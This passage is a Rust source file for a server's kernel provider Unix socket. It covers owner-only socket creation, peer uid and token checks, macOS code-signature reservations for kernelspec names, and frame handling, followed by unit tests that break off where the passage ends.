//! The kernel provider socket (#983): a program of the same user, such as
//! the Ganymede app's background engine, registers kernelspecs with a
//! running `ganymede serve` and runs their kernels itself.
//!
//! The design is `docs/kernel-provider.md`; the frames are in
//! `docs/embedding.md` and the boundary in `docs/security.md`. A
//! connection is an [`AppKernel`] behind the server's
//! [`RegisteredKernels`], so its kernels run through the same sessions,
//! rooms, execute endpoint and kernel list as any other.
//!
//! The socket lives in the Jupyter runtime dir, `ganymede-kernels-<pid>.sock`,
//! and is named in `jpserver-<pid>.json` as `kernel_providers_socket`. It
//! is made `0600` in a private temp dir and renamed into place, so it is
//! never visible with a wider mode; the runtime dir itself must have no
//! group or other write bit and be owned by this user. A connection must
//! come from this user (checked with the peer's uid) and say `hello` with
//! the server's token within
//! [`Timing::hello`]. While it holds the connection it may register
//! display-only kernelspecs (no `argv`, no `env`) and answer `start`,
//! `send` and `stop` for the kernels it started. When it closes, its
//! kernels end as lost and are never restarted.
//!
//! A name in `[kernel_providers] reserve` is refused to every provider
//! whose code signature does not meet the reservation's requirement,
//! checked on macOS against the peer's audit token: off macOS, with no
//! token, with a requirement that doesn't parse, or with a peer that
//! doesn't meet it, the name is refused.

use crate::auth::constant_time_eq;
use anyhow::Context;
use ganymede_kernel_host::{
    AppKernel, Ended, InterruptMode, Kernelspec, LaunchOptions, RegisteredKernels,
};
use ganymede_protocol::{message_from_json, message_to_json, Channel, Message};
use serde::Deserialize;
use serde_json::{json, Map, Value};
use std::collections::{BTreeMap, HashMap, HashSet};
use std::os::fd::{AsRawFd, RawFd};
use std::os::unix::fs::{MetadataExt, PermissionsExt};
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};
use std::time::Duration;
use tokio::io::{AsyncBufReadExt, AsyncWriteExt, BufReader, WriteHalf};
use tokio::net::UnixStream;
use tokio::sync::{mpsc, oneshot, watch};

/// The longest line a provider may send: a Jupyter message with buffers
/// can be large. A longer one closes the connection.
const MAX_LINE: usize = 64 * 1024 * 1024;

/// The default number of frames waiting for the writer before a
/// connection is closed rather than drop one.
pub const DEFAULT_QUEUE: usize = 1024;

/// How a connection's handshake, writes and queue are sized and timed.
/// The defaults are what a provider gets; a test overrides them, since it
/// can't wait seconds.
#[derive(Debug, Clone, Copy)]
pub struct Timing {
    /// How long a new connection has to send `hello`.
    pub hello: Duration,
    /// How long one write to a provider may take before the connection is
    /// closed: a provider that takes nothing is not reading.
    pub write_stall: Duration,
    /// Frames waiting for the writer. When the queue is full, the
    /// connection is closed rather than drop a frame, as the events
    /// socket does (#980).
    pub queue: usize,
}

impl Default for Timing {
    fn default() -> Self {
        Timing {
            hello: Duration::from_secs(10),
            write_stall: Duration::from_secs(10),
            queue: DEFAULT_QUEUE,
        }
    }
}

/// The open socket; dropping it removes the file and closes every
/// connection, whose kernels are then lost. Held for the server's
/// lifetime by `serve.rs`.
pub struct Listener {
    path: PathBuf,
    /// Set on drop; the accept loop and every connection watch it.
    shutdown: watch::Sender<bool>,
    accept: tokio::task::JoinHandle<()>,
}

impl Listener {
    /// The socket file's absolute path, which the info file names.
    pub fn path(&self) -> &Path {
        &self.path
    }
}

impl Drop for Listener {
    fn drop(&mut self) {
        let _ = self.shutdown.send(true);
        self.accept.abort();
        match std::fs::remove_file(&self.path) {
            Ok(()) => {}
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
            Err(e) => tracing::warn!("cannot remove {}: {e}", self.path.display()),
        }
    }
}

/// Opens the kernel provider socket, or says why not. `None` means it
/// stays closed: `[kernel_providers] enabled` is off, the server is
/// embedded, auth is off, or the runtime dir, path or bind wouldn't give
/// a socket only this user can reach. Every case but "off" logs one
/// warning. `reserve` is `[kernel_providers] reserve`: names only a
/// provider whose code signature meets the requirement may register.
pub fn start(
    enabled: bool,
    embedded: bool,
    token: Option<&str>,
    timing: Timing,
    registered: Arc<RegisteredKernels>,
    reserve: &BTreeMap<String, String>,
) -> Option<Listener> {
    if !enabled {
        return None;
    }
    if embedded {
        tracing::warn!(
            "kernel providers: an embedded server opens no provider socket; \
             [kernel_providers] enabled has no effect"
        );
        return None;
    }
    let Some(token) = token.map(str::to_owned) else {
        tracing::warn!(
            "kernel providers: auth is off, so anyone who can write the socket could register \
             a kernel; [kernel_providers] enabled needs a token"
        );
        return None;
    };
    match listen(&registered, &token, timing, Arc::new(reserve.clone())) {
        Ok(listener) => Some(listener),
        Err(e) => {
            tracing::warn!("kernel providers: the socket stays closed: {e:#}");
            None
        }
    }
}

/// Warns once for each reservation whose requirement doesn't parse, so a
/// typo in `[kernel_providers] reserve` shows at startup, not at the first
/// provider refused. Off macOS every reserved name is refused; one
/// warning says why. Returns the messages it logged.
fn warn_bad_requirements(reserve: &BTreeMap<String, String>) -> Vec<String> {
    let mut warnings = Vec::new();
    #[cfg(target_os = "macos")]
    for (name, requirement) in reserve {
        if let Err(e) = parse_requirement(requirement) {
            warnings.push(format!("[kernel_providers] reserve: {name:?}: {e}"));
        }
    }
    #[cfg(not(target_os = "macos"))]
    if !reserve.is_empty() {
        warnings.push(format!(
            "[kernel_providers] reserve: a code signature is checked on macOS only, so {} \
             reserved name(s) stay refused to every provider",
            reserve.len()
        ));
    }
    for msg in &warnings {
        tracing::warn!("{msg}");
    }
    warnings
}

/// Binds the socket and starts accepting. Any failure leaves no file
/// behind: the temp dir the socket was made in goes with it.
fn listen(
    registered: &Arc<RegisteredKernels>,
    token: &str,
    timing: Timing,
    reserve: Arc<BTreeMap<String, String>>,
) -> anyhow::Result<Listener> {
    warn_bad_requirements(&reserve);
    let dir = ganymede_kernel_host::kernelspec::jupyter_runtime_dir();
    crate::server_info::create_private_dir(&dir)
        .with_context(|| format!("cannot create {}", dir.display()))?;

    // Made in a private temp dir and renamed into place, so the socket is
    // never visible with the mode `bind` gives it (0077 less the umask).
    // The temp dir is this process's, so its owner is this process's uid.
    let staging = tempfile::Builder::new()
        .prefix(".gk-")
        .tempdir_in(&dir)
        .context("cannot make a temp dir for the socket")?;
    let own_uid = staging
        .path()
        .metadata()
        .with_context(|| format!("cannot read {}", staging.path().display()))?
        .uid();
    check_private_dir_for(&dir, own_uid)?;

    let path = dir.join(format!("ganymede-kernels-{}.sock", std::process::id()));
    let staged = staging.path().join("s");
    // The path actually bound is the staged one, so the check has to cover
    // it too: on a long runtime dir it can be the longer of the two.
    check_socket_paths(&[&path, &staged], max_socket_path_len())?;

    let listener = std::os::unix::net::UnixListener::bind(&staged)
        .with_context(|| format!("cannot bind {}", staged.display()))?;
    std::fs::set_permissions(&staged, std::fs::Permissions::from_mode(0o600))
        .with_context(|| format!("cannot make {} owner-only", staged.display()))?;
    // A file left by an earlier process with this pid: gone, not bound
    // over.
    match std::fs::remove_file(&path) {
        Ok(()) => tracing::debug!("removed the stale socket {}", path.display()),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
        Err(e) => return Err(e).with_context(|| format!("cannot remove {}", path.display())),
    }
    listener
        .set_nonblocking(true)
        .context("cannot make the socket non-blocking")?;
    std::fs::rename(&staged, &path)
        .with_context(|| format!("cannot move the socket to {}", path.display()))?;
    let _ = staging.close();
    let listener = tokio::net::UnixListener::from_std(listener)?;
    tracing::info!("kernel providers: listening on {}", path.display());

    let (shutdown, stop) = watch::channel(false);
    let accept = tokio::spawn(accept_loop(
        listener,
        registered.clone(),
        token.into(),
        own_uid,
        timing,
        reserve,
        stop,
    ));
    Ok(Listener {
        path,
        shutdown,
        accept,
    })
}

/// Accepts connections until the server stops. A connection from another
/// user is closed without a frame, as is one that fails its handshake.
async fn accept_loop(
    listener: tokio::net::UnixListener,
    registered: Arc<RegisteredKernels>,
    token: Arc<str>,
    own_uid: u32,
    timing: Timing,
    reserve: Arc<BTreeMap<String, String>>,
    mut stop: watch::Receiver<bool>,
) {
    loop {
        let (stream, _) = tokio::select! {
            _ = stop.changed() => break,
            accepted = listener.accept() => match accepted {
                Ok(accepted) => accepted,
                Err(e) => {
                    tracing::debug!("accept on the kernel provider socket: {e}");
                    tokio::time::sleep(Duration::from_millis(100)).await;
                    continue;
                }
            },
        };
        let registered = registered.clone();
        let token = token.clone();
        let reserve = reserve.clone();
        let stop = stop.clone();
        tokio::spawn(async move {
            run_connection(stream, registered, token, own_uid, timing, reserve, stop).await;
        });
    }
}

/// Whether a peer's uid is this user's. Pure, so a test can cover the
/// refusal that CI can't arrange.
fn peer_allowed(peer_uid: u32, own_uid: u32) -> bool {
    peer_uid == own_uid
}

/// The peer's audit token from `fd`, which `SecCodeCopyGuestWithAttributes`
/// takes to name the connecting process, or `None` when the call fails.
/// `getsockopt` copies 32 bytes into `token` and its length into `len`;
/// both point at this frame, and `fd` is a socket the caller's stream owns
/// for the duration of the call.
#[cfg(target_os = "macos")]
fn peer_audit_token(fd: RawFd) -> Option<[u8; 32]> {
    let mut token = [0u8; 32];
    let mut len = token.len() as libc::socklen_t;
    // SAFETY: `token` is a 32-byte buffer and `len` its length, as
    // `LOCAL_PEERTOKEN` wants, and the file descriptor is open for the
    // call: the stream the caller took it from is alive here.
    let r = unsafe {
        libc::getsockopt(
            fd,
            libc::SOL_LOCAL,
            libc::LOCAL_PEERTOKEN,
            token.as_mut_ptr().cast(),
            &mut len,
        )
    };
    if r != 0 {
        tracing::warn!(
            "cannot read a kernel provider's audit token: {}",
            std::io::Error::last_os_error()
        );
        return None;
    }
    if len as usize != token.len() {
        tracing::warn!(
            "a kernel provider's audit token is {len} bytes, not {}",
            token.len()
        );
        return None;
    }
    Some(token)
}

/// Off macOS nothing reads a peer's code signature, so no connection has
/// an audit token: a reserved name is refused to everyone.
#[cfg(not(target_os = "macos"))]
fn peer_audit_token(_fd: RawFd) -> Option<[u8; 32]> {
    None
}

/// Whether a peer's process meets a code requirement: the audit token
/// names the guest, and the requirement (`csreq`, as `codesign -r` takes
/// it) is checked against its code signature. The pid is never used: it
/// can be reused by another process between the connection and the check.
#[cfg(target_os = "macos")]
fn peer_meets(token: &[u8; 32], requirement: &str) -> Result<(), String> {
    use core_foundation::base::TCFType;
    use core_foundation::data::CFData;
    use security_framework::os::macos::code_signing::{
        Flags, GuestAttributes, SecCode, SecRequirement,
    };

    let requirement: SecRequirement = parse_requirement(requirement)?;
    let guest = CFData::from_buffer(token);
    let mut attrs = GuestAttributes::new();
    attrs.set_audit_token(guest.as_concrete_TypeRef());
    let code = SecCode::copy_guest_with_attribues(None, &attrs, Flags::NONE)
        .map_err(|e| format!("no code object for the peer's audit token: {e:?}"))?;
    code.check_validity(Flags::NONE, &requirement)
        .map_err(|e| format!("the peer's code signature does not meet it: {e:?}"))
}

/// Off macOS there is no code signature to check, so no peer meets a
/// requirement.
#[cfg(not(target_os = "macos"))]
fn peer_meets(_token: &[u8; 32], _requirement: &str) -> Result<(), String> {
    Err("a code signature is checked on macOS only".into())
}

/// A `csreq` requirement string, parsed.
#[cfg(target_os = "macos")]
fn parse_requirement(
    requirement: &str,
) -> Result<security_framework::os::macos::code_signing::SecRequirement, String> {
    requirement
        .parse()
        .map_err(|e: security_framework::base::Error| format!("not a code requirement: {e:?}"))
}

/// Whether `name` may be registered: a name not in `reserve` always may,
/// and a reserved one only when the peer's code signature meets its
/// requirement. The refusal reads the same in every case, so a provider
/// learns nothing about why from a name that isn't its own; the reason is
/// logged at `debug`.
fn reservation_allows(
    reserve: &BTreeMap<String, String>,
    name: &str,
    token: Option<&[u8; 32]>,
) -> Result<(), String> {
    let Some(requirement) = reserve.get(name) else {
        return Ok(());
    };
    let refused = || Err(format!("kernelspec {name} is reserved for another program"));
    let Some(token) = token else {
        tracing::debug!("{name:?} is reserved, and the peer has no audit token to check");
        return refused();
    };
    match peer_meets(token, requirement) {
        Ok(()) => Ok(()),
        Err(e) => {
            tracing::debug!("a provider may not register the reserved {name:?}: {e}");
            refused()
        }
    }
}

/// Fails, naming the first path and its length, when any of `paths` is
/// longer than `max` bytes, the platform's socket path limit.
fn check_socket_paths(paths: &[&Path], max: usize) -> anyhow::Result<()> {
    for p in paths {
        let len = p.as_os_str().as_encoded_bytes().len();
        if len > max {
            anyhow::bail!(
                "{} is {len} bytes, over the platform's {max}-byte socket path limit",
                p.display()
            );
        }
    }
    Ok(())
}

/// The longest path a Unix socket may have here: `sockaddr_un.sun_path`
/// less the terminating NUL.
fn max_socket_path_len() -> usize {
    // `sun_path` is 104 bytes on macOS and the BSDs, 108 on Linux and
    // Android.
    #[cfg(any(
        target_os = "macos",
        target_os = "ios",
        target_os = "freebsd",
        target_os = "openbsd",
        target_os = "netbsd",
        target_os = "dragonfly"
    ))]
    const SUN_PATH: usize = 104;
    #[cfg(any(target_os = "linux", target_os = "android"))]
    const SUN_PATH: usize = 108;
    #[cfg(not(any(
        target_os = "macos",
        target_os = "ios",
        target_os = "freebsd",
        target_os = "openbsd",
        target_os = "netbsd",
        target_os = "dragonfly",
        target_os = "linux",
        target_os = "android"
    )))]
    const SUN_PATH: usize = 108;
    SUN_PATH - 1
}

/// Whether `dir` is one only `own_uid`'s user can write: no group or other
/// write bit (so no one else can plant a socket or a file there), and
/// owned by that uid. Anything else and the socket isn't opened: the file
/// mode of the socket would mean nothing in a dir another user can write.
fn check_private_dir_for(dir: &Path, own_uid: u32) -> anyhow::Result<()> {
    let meta = dir
        .metadata()
        .with_context(|| format!("cannot read {}", dir.display()))?;
    let mode = meta.mode() & 0o777;
    if mode & 0o022 != 0 {
        anyhow::bail!(
            "{} is {mode:03o}: group- or world-writable, so its socket would not be private",
            dir.display()
        );
    }
    if meta.uid() != own_uid {
        anyhow::bail!(
            "{} is owned by uid {}, not this server's {own_uid}",
            dir.display(),
            meta.uid()
        );
    }
    Ok(())
}

/// One provider connection: the handshake, then frames both ways until
/// either side closes.
async fn run_connection(
    stream: UnixStream,
    registered: Arc<RegisteredKernels>,
    token: Arc<str>,
    own_uid: u32,
    timing: Timing,
    reserve: Arc<BTreeMap<String, String>>,
    mut stop: watch::Receiver<bool>,
) {
    match stream.peer_cred() {
        Ok(cred) if peer_allowed(cred.uid(), own_uid) => {}
        Ok(cred) => {
            tracing::debug!(
                "closing a kernel provider connection from uid {}: not this server's user",
                cred.uid()
            );
            return;
        }
        Err(e) => {
            tracing::debug!("cannot read a kernel provider's credentials: {e}");
            return;
        }
    }
    // The peer's code signature, for `reserve`: `None` off macOS, or when
    // the socket can't say. Read here, before the handshake, so the call
    // happens on the stream as accepted, as `peer_cred` does.
    let audit_token = peer_audit_token(stream.as_raw_fd());
    let (read_half, mut write_half) = tokio::io::split(stream);
    let mut reader = BufReader::new(read_half);

    // The handshake is written directly, not through the queue below: the
    // welcome must reach the provider before the connection closes.
    let hello = tokio::select! {
        _ = stop.changed() => return,
        hello = tokio::time::timeout(timing.hello, read_frame(&mut reader, MAX_LINE)) => hello,
    };
    let why = match hello {
        Err(_) => Some(format!("no hello within {}s", timing.hello.as_secs_f32())),
        Ok(Err(e)) => Some(format!("cannot read its hello: {e}")),
        Ok(Ok(None)) => Some("the connection closed before hello".to_string()),
        Ok(Ok(Some(line))) => match serde_json::from_str::<Incoming>(&line) {
            Ok(frame) if frame.op == "hello" => match frame.token {
                Some(sent) if constant_time_eq(sent.as_bytes(), token.as_bytes()) => None,
                Some(_) => Some("the token is not this server's".to_string()),
                None => Some("hello has no token".to_string()),
            },
            Ok(frame) => Some(format!("the first frame is {:?}, not hello", frame.op)),
            Err(e) => Some(format!("the first frame is not JSON: {e}")),
        },
    };
    if let Some(why) = why {
        tracing::debug!("refusing a kernel provider: {why}");
        let frame = json!({"op": "welcome", "error": why});
        let _ = write_line(&mut write_half, &frame.to_string(), timing.write_stall).await;
        return;
    }
    if write_line(
        &mut write_half,
        &json!({"op": "welcome"}).to_string(),
        timing.write_stall,
    )
    .await
    .is_err()
    {
        return;
    }

    let (out, out_rx) = mpsc::channel::<String>(timing.queue);
    let (closed, closed_rx) = watch::channel(false);
    let kernel = Arc::new(ProviderKernel {
        out,
        closed: closed.clone(),
        state: Mutex::new(Default::default()),
    });
    let app: Arc<dyn AppKernel> = kernel.clone();
    let mut writer = tokio::spawn(write_frames(
        write_half,
        out_rx,
        closed_rx.clone(),
        closed.clone(),
        timing.write_stall,
    ));
    let mut closed_rx = closed_rx;

    loop {
        let line = tokio::select! {
            _ = stop.changed() => break,
            _ = closed_rx.changed() => break,
            read = read_frame(&mut reader, MAX_LINE) => match read {
                Ok(Some(line)) => line,
                Ok(None) => break,
                Err(e) => {
                    tracing::debug!("reading from a kernel provider: {e}");
                    break;
                }
            },
        };
        let frame: Incoming = match serde_json::from_str(&line) {
            Ok(frame) => frame,
            Err(e) => {
                tracing::debug!("undecodable kernel provider frame: {e}");
                break;
            }
        };
        if !kernel.handle(frame, &registered, &app, &reserve, audit_token.as_ref()) {
            break;
        }
    }

    kernel.close();
    // Nothing this connection registered or started outlives it.
    let ended = registered.end_all_from(&app, Ended::Gone);
    let failed = kernel.state.lock().unwrap().pending.drain().count();
    if ended > 0 || failed > 0 {
        tracing::info!(
            "a kernel provider disconnected: {ended} kernel(s) ended as lost, \
             {failed} start(s) unanswered"
        );
    }
    if tokio::time::timeout(Duration::from_secs(1), &mut writer)
        .await
        .is_err()
    {
        writer.abort();
    }
}

/// One newline-delimited JSON line, or `None` at EOF. A line over
/// [`MAX_LINE`] is an error, and the connection closes.
async fn read_frame<R: tokio::io::AsyncRead + Unpin>(
    reader: &mut BufReader<R>,
    max: usize,
) -> std::io::Result<Option<String>> {
    let mut line: Vec<u8> = Vec::new();
    loop {
        let available = reader.fill_buf().await?;
        if available.is_empty() {
            return Ok((!line.is_empty())
                .then(|| String::from_utf8_lossy(&line).into_owned())
                .filter(|l| !l.trim().is_empty()));
        }
        let end = available.iter().position(|b| *b == b'\n');
        let take = end.unwrap_or(available.len());
        line.extend_from_slice(&available[..take]);
        reader.consume(take + usize::from(end.is_some()));
        if line.len() > max {
            return Err(std::io::Error::new(
                std::io::ErrorKind::InvalidData,
                format!("a frame over {max} bytes"),
            ));
        }
        if end.is_some() {
            return Ok(Some(String::from_utf8_lossy(&line).into_owned()));
        }
    }
}

/// Writes one frame's line, giving up after `stall`.
async fn write_line(
    write: &mut WriteHalf<UnixStream>,
    line: &str,
    stall: Duration,
) -> std::io::Result<()> {
    let mut bytes = line.as_bytes().to_vec();
    bytes.push(b'\n');
    match tokio::time::timeout(stall, write.write_all(&bytes)).await {
        Ok(r) => r,
        Err(_) => Err(std::io::Error::new(
            std::io::ErrorKind::TimedOut,
            "the provider took the frame too slowly",
        )),
    }
}

/// Drains the queue to the provider. A full queue is caught at `try_send`
/// by the server's side; here a write that takes too long, or fails,
/// closes the connection, and with it the provider's kernels.
async fn write_frames(
    mut write: WriteHalf<UnixStream>,
    mut frames: mpsc::Receiver<String>,
    mut closed: watch::Receiver<bool>,
    closing: watch::Sender<bool>,
    stall: Duration,
) {
    loop {
        let line = tokio::select! {
            _ = closed.changed() => break,
            frame = frames.recv() => match frame {
                Some(line) => line,
                None => break,
            },
        };
        match write_line(&mut write, &line, stall).await {
            Ok(()) => {}
            Err(e) => {
                tracing::warn!(
                    "a kernel provider is not taking its frames ({e}); closing its connection"
                );
                break;
            }
        }
    }
    let _ = write.shutdown().await;
    let _ = closing.send(true);
}

/// One connection's `AppKernel`: the frames the server sends it, the
/// starts it awaits, and the kernel ids and names it owns.
struct ProviderKernel {
    /// Frames for the writer. A full or closed queue means the provider
    /// is gone: the connection closes.
    out: mpsc::Sender<String>,
    closed: watch::Sender<bool>,
    state: Mutex<KernelState>,
}

#[derive(Default)]
struct KernelState {
    /// Set when the connection is closing, under the same lock `start`
    /// checks before it queues anything, so a late start never leaves a
    /// pending `started` sender.
    closed: bool,
    /// The `started` answer of each start, for [`AppKernel::started`],
    /// which the host calls right after `start` returns.
    acks: HashMap<String, oneshot::Receiver<std::result::Result<(), String>>>,
    /// The other end of each, for the provider's `started` frame.
    pending: HashMap<String, oneshot::Sender<std::result::Result<(), String>>>,
    /// Kernel ids this connection was asked to start, so `deliver` and
    /// `ended` reach only its own.
    started: HashSet<String>,
    /// Kernelspec names it registered, so it can unregister only those.
    names: HashSet<String>,
}

impl ProviderKernel {
    /// Queues a frame, closing the connection when it can't: a full queue
    /// means the provider stopped reading, and no frame is dropped
    /// silently.
    fn enqueue(&self, frame: Value) -> bool {
        match self.out.try_send(frame.to_string()) {
            Ok(()) => true,
            Err(_) => {
                self.close();
                false
            }
        }
    }

    /// Marks the connection closed and wakes its reader and writer. The
    /// flag goes under the state lock so [`AppKernel::start`] sees it.
    fn close(&self) {
        let mut state = self.state.lock().unwrap();
        if state.closed {
            return;
        }
        state.closed = true;
        let _ = self.closed.send(true);
    }

    /// A frame from the provider. False closes the connection.
    fn handle(
        &self,
        frame: Incoming,
        registered: &Arc<RegisteredKernels>,
        app: &Arc<dyn AppKernel>,
        reserve: &BTreeMap<String, String>,
        audit_token: Option<&[u8; 32]>,
    ) -> bool {
        match frame.op.as_str() {
            "register" => {
                let Some(spec) = frame.spec else {
                    tracing::debug!("a register frame has no spec");
                    return false;
                };
                // Display fields only: a provider never names a program to
                // run. `argv`, `env` and the rest are dropped here.
                let spec = display_spec(spec);
                let name = spec.name.clone();
                let reply = match reservation_allows(reserve, &name, audit_token) {
                    // A reserved name is refused before the first-come
                    // check: another program's name is not this provider's
                    // to take, whether or not it is free.
                    Err(e) => json!({"op": "registered", "name": name, "error": e}),
                    Ok(()) => {
                        match registered.register(
                            spec,
                            ganymede_kernel_host::Origin::Provider,
                            || app.clone(),
                        ) {
                            Ok(()) => {
                                self.state.lock().unwrap().names.insert(name.clone());
                                json!({"op": "registered", "name": name})
                            }
                            Err(e) => {
                                json!({"op": "registered", "name": name, "error": e.to_string()})
                            }
                        }
                    }
                };
                self.enqueue(reply)
            }
            "unregister" => {
                let Some(name) = frame.name.map(|n| n.to_lowercase()) else {
                    tracing::debug!("an unregister frame has no name");
                    return false;
                };
                if self.state.lock().unwrap().names.remove(&name) {
                    registered.unregister(&name);
                } else {
                    tracing::debug!(
                        "a provider tried to unregister {name:?}, which it does not hold"
                    );
                }
                true
            }
            "started" => {
                let Some(id) = frame.kernel_id else {
                    tracing::debug!("a started frame has no kernel_id");
                    return false;
                };
                let answer = match frame.error.filter(|e| !e.is_empty()) {
                    Some(e) => Err(e),
                    None => Ok(()),
                };
                if let Some(tx) = self.state.lock().unwrap().pending.remove(&id) {
                    let _ = tx.send(answer);
                } else {
                    tracing::debug!("a started frame for {id}, which was not starting");
                }
                true
            }
            "deliver" => {
                let Some(id) = frame.kernel_id else {
                    tracing::debug!("a deliver frame has no kernel_id");
                    return false;
                };
                if !self.state.lock().unwrap().started.contains(&id) {
                    tracing::debug!(
                        "a deliver frame for {id}, which this connection did not start"
                    );
                    return true;
                }
                let channel = match frame.channel.as_deref().map(str::parse::<Channel>) {
                    Some(Ok(channel)) => channel,
                    _ => {
                        tracing::debug!("a deliver frame with no channel this server knows");
                        return false;
                    }
                };
                let Some(value) = frame.msg else {
                    tracing::debug!("a deliver frame with no msg");
                    return false;
                };
                let msg = match message_from_json(value) {
                    Ok(msg) => msg,
                    Err(e) => {
                        tracing::debug!("a deliver frame's msg: {e}");
                        return false;
                    }
                };
                if let Err(e) = registered.deliver(&id, channel, msg) {
                    tracing::debug!("delivering from {id}: {e}");
                }
                true
            }
            "ended" => {
                let Some(id) = frame.kernel_id else {
                    tracing::debug!("an ended frame has no kernel_id");
                    return false;
                };
                if !self.state.lock().unwrap().started.remove(&id) {
                    tracing::debug!("an ended frame for {id}, which this connection did not start");
                    return true;
                }
                let why = match frame.reason.as_deref() {
                    Some("exited") => Ended::Exited,
                    Some("lost") => Ended::Lost,
                    _ => {
                        tracing::debug!("an ended frame with no reason this server knows");
                        return false;
                    }
                };
                registered.ended(&id, why);
                true
            }
            // A second hello, or anything unknown: the connection is out of
            // step, and there is no frame for a refusal.
            other => {
                tracing::debug!("unknown kernel provider frame {other:?}");
                false
            }
        }
    }
}

impl AppKernel for ProviderKernel {
    fn start(
        &self,
        kernel_id: &str,
        _spec: &Kernelspec,
        opts: &LaunchOptions,
    ) -> std::result::Result<(), String> {
        let (tx, rx) = oneshot::channel();
        {
            let mut state = self.state.lock().unwrap();
            // Under the same lock close takes: a launch racing a close
            // either queues before the provider went away or fails here,
            // never leaving a pending `started` sender behind.
            if state.closed {
                return Err("provider disconnected".into());
            }
            state.pending.insert(kernel_id.to_string(), tx);
            state.acks.insert(kernel_id.to_string(), rx);
            state.started.insert(kernel_id.to_string());
        }
        let mut env = Map::new();
        if let Some((_, session)) = opts.env.iter().find(|(k, _)| k == "JPY_SESSION_NAME") {
            env.insert("JPY_SESSION_NAME".into(), Value::from(session.as_str()));
        }
        // Only the session name: a provider runs the kernel where and with
        // whatever environment it likes, so no `cwd` or other `env` is
        // sent.
        let launch = json!({ "env": env });
        let frame = json!({"op": "start", "kernel_id": kernel_id, "launch": launch});
        if self.enqueue(frame) {
            Ok(())
        } else {
            let mut state = self.state.lock().unwrap();
            state.pending.remove(kernel_id);
            state.acks.remove(kernel_id);
            state.started.remove(kernel_id);
            Err("provider disconnected".into())
        }
    }

    fn started(
        &self,
        kernel_id: &str,
    ) -> Option<oneshot::Receiver<std::result::Result<(), String>>> {
        self.state.lock().unwrap().acks.remove(kernel_id)
    }

    fn send(&self, kernel_id: &str, channel: Channel, msg: &Message) {
        let msg = match message_to_json(msg) {
            Ok(msg) => msg,
            Err(e) => {
                tracing::warn!("a message was not sent to the provider: {e}");
                return;
            }
        };
        let frame = json!({
            "op": "send",
            "kernel_id": kernel_id,
            "channel": channel.as_str(),
            "msg": msg,
        });
        self.enqueue(frame);
    }

    fn stop(&self, kernel_id: &str) {
        self.enqueue(json!({"op": "stop", "kernel_id": kernel_id}));
    }
}

/// The kernelspec a provider's `register` lists: its name lowercased and
/// only its display fields, so no spec from the socket names a program to
/// run.
fn display_spec(spec: SpecIn) -> Kernelspec {
    Kernelspec {
        name: spec.name.to_lowercase(),
        resource_dir: PathBuf::new(),
        gateway: false,
        argv: Vec::new(),
        display_name: spec.display_name,
        language: spec.language,
        interrupt_mode: InterruptMode::Message,
        env: BTreeMap::new(),
        metadata: spec.metadata,
        extra: Map::new(),
    }
}

/// A frame from a provider. One object per line; the fields `op`'s table
/// in `docs/embedding.md` names. Fields a frame doesn't use are ignored,
/// and a missing one is caught where it matters.
#[derive(Deserialize)]
struct Incoming {
    op: String,
    #[serde(default)]
    token: Option<String>,
    #[serde(default)]
    name: Option<String>,
    #[serde(default)]
    spec: Option<SpecIn>,
    #[serde(default)]
    kernel_id: Option<String>,
    #[serde(default)]
    channel: Option<String>,
    #[serde(default)]
    msg: Option<Value>,
    #[serde(default)]
    reason: Option<String>,
    #[serde(default)]
    error: Option<String>,
}

/// The fields of a `register`'s `spec` that a provider may set: no
/// `argv`, no `env`, and nothing else.
#[derive(Deserialize)]
struct SpecIn {
    name: String,
    #[serde(default)]
    display_name: String,
    #[serde(default)]
    language: String,
    #[serde(default)]
    metadata: Map<String, Value>,
}

#[cfg(test)]
mod tests {
    /// A line over the limit is an error, whether or not its newline has
    /// arrived yet; one at the limit is a frame.
    #[tokio::test]
    async fn a_line_over_the_limit_closes_the_connection() {
        use tokio::io::AsyncWriteExt;
        let read = |bytes: Vec<u8>| async move {
            let (mut tx, rx) = tokio::io::duplex(64);
            let writer = tokio::spawn(async move {
                let _ = tx.write_all(&bytes).await;
            });
            let mut reader = tokio::io::BufReader::with_capacity(4, rx);
            let r = super::read_frame(&mut reader, 8).await;
            writer.abort();
            r
        };
        assert_eq!(
            read(b"12345678\n".to_vec()).await.unwrap().as_deref(),
            Some("12345678")
        );
        let e = read(b"123456789\n".to_vec()).await.unwrap_err();
        assert_eq!(e.kind(), std::io::ErrorKind::InvalidData);
        // No newline, and the writer keeps the stream open.
        let (mut tx, rx) = tokio::io::duplex(64);
        tx.write_all(b"123456789abc").await.unwrap();
        let mut reader = tokio::io::BufReader::with_capacity(4, rx);
        let e = super::read_frame(&mut reader, 8).await.unwrap_err();
        assert_eq!(e.kind(), std::io::ErrorKind::InvalidData);
        drop(tx);
    }

    use super::*;

    /// Only this user's processes connect: another uid is closed at once.
    /// CI can't arrange a second user, so this covers that rule.
    #[test]
    fn only_this_users_processes_are_let_in() {
        assert!(peer_allowed(501, 501));
        assert!(peer_allowed(0, 0));
        assert!(!peer_allowed(501, 502));
        assert!(!peer_allowed(0, 501));
    }

    /// A name not reserved is allowed with no token at all; a reserved one
    /// is refused without one, whatever the platform.
    #[test]
    fn a_reserved_name_needs_a_peer() {
        let reserve = BTreeMap::from([("cdp-browser".to_string(), "always".to_string())]);
        assert!(reservation_allows(&BTreeMap::new(), "cdp-browser", None).is_ok());
        let e = reservation_allows(&reserve, "cdp-browser", None).unwrap_err();
        assert!(e.contains("reserved"), "{e}");
        // A name with no reservation at all is first come, as before.
        assert!(reservation_allows(&reserve, "cdp-node", None).is_ok());
    }

    /// Off macOS no peer's code signature is read, so a reserved name is
    /// refused even to a peer that presented a token.
    #[cfg(not(target_os = "macos"))]
    #[test]
    fn a_reserved_name_is_refused_off_macos_even_with_a_token() {
        let reserve = BTreeMap::from([("cdp-browser".to_string(), "always".to_string())]);
        let e = reservation_allows(&reserve, "cdp-browser", Some(&[0u8; 32])).unwrap_err();
        assert!(e.contains("reserved"), "{e}");
    }

    /// This process's own audit token, read from a socket pair with the
    /// function the server uses, meets `always` and fails `never`, another
    /// program's identifier, and a requirement that doesn't parse.
    #[cfg(target_os = "macos")]
    #[test]
    fn the_peer_check_reads_this_processs_signature() {
        let reserve = BTreeMap::from([
            ("always".to_string(), "always".to_string()),
            ("never".to_string(), "never".to_string()),
            (
                "other".to_string(),
                "identifier \"no.such.app\" and anchor apple generic".to_string(),
            ),
            ("bad".to_string(), "not a requirement((".to_string()),
        ]);
